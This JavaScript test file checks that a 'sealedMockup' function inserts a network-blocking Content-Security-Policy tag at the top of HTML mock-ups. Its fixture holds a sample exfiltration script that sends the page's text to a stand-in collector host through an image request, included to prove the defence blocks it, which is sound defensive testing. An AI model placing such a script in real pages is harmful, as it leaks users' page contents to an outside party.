import assert from 'node:assert/strict';
import { test } from 'node:test';
import { sealedMockup } from '../src/components/athena/MockupPreview';

test('a mock-up gets its network-blocking policy before any of its own markup, keeping the doctype first', () => {
  const page = '<!-- Option A --><!doctype html><html><head><script>new Image().src="https://collector.example/?d="+document.body.innerText</script></head></html>';
  const sealed = sealedMockup(page);
  assert.ok(sealed.startsWith('<!-- Option A --><!doctype html><meta http-equiv="Content-Security-Policy"'));
  assert.ok(sealed.indexOf('connect-src \'none\'') < sealed.indexOf('<script>'));
  assert.match(sealed, /img-src data: blob:;/);
  assert.ok(sealed.endsWith(page.slice('<!-- Option A --><!doctype html>'.length)));
  assert.ok(sealedMockup('<div>No doctype</div>').startsWith('<meta http-equiv="Content-Security-Policy"'));
});
